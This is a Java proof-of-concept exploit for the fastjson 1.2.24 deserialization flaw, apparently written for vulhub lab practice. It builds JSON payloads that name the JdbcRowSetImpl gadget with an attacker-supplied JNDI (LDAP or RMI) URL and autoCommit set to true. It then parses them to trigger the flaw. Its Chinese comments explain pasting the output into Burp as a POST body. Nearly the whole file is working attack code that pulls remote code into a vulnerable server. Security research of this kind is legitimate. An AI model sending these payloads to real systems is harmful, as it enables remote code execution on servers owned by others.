package com.nk7.demo;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.parser.Feature;
import com.alibaba.fastjson.parser.ParserConfig;

public class PocJdbc124 {

    private static final String TYPE_JDBC_ROW_SET = "com.sun.rowset.JdbcRowSetImpl";

    private static final String DEFAULT_JNDI = "ldap://127.0.0.1:1389/TouchFile";
    public static final String DEFAULT_JNDI_RMI = "rmi://127.0.0.1:10000/TouchFile";
    public static final String DEFAULT_JNDI_LDAP = DEFAULT_JNDI;

    public static void main(String[] args) {
        String jndiUrl = args.length > 0 ? args[0] : DEFAULT_JNDI;
        deserialize(buildPayloadFlat(jndiUrl));
        deserialize(buildPayloadNestedB(jndiUrl));
    }

    /** 返回值可作 POST body，Burp 粘贴；与带外层 {@code b} 的 {@link #buildPayloadNestedB} 二选一。 */
    public static String buildPayloadFlat(String dataSourceName) {
        return "{"
                + "\"@type\":\"" + TYPE_JDBC_ROW_SET + "\","
                + "\"dataSourceName\":\"" + escapeJson(dataSourceName) + "\","
                + "\"autoCommit\":true"
                + "}";
    }

    /**
     * vulhub / Linux Burp：POST 正文常用 {@code {"b":{...}}}；本方法返回值即该 body（与 Repeater 粘贴 JSON 等价，仅空格换行可不同）。
     */
    public static String buildPayloadNestedB(String dataSourceName) {
        String inner = buildPayloadFlat(dataSourceName);
        String body = inner.substring(1, inner.length() - 1);
        return "{\"b\":{" + body + "}}";
    }

    public static Object deserialize(String json) {
        ParserConfig parserConfig = new ParserConfig();
        return JSON.parseObject(json, Object.class, parserConfig, Feature.SupportNonPublicField);
    }

    private static String escapeJson(String s) {
        if (s == null) {
            return "";
        }
        return s.replace("\\", "\\\\").replace("\"", "\\\"");
    }
}
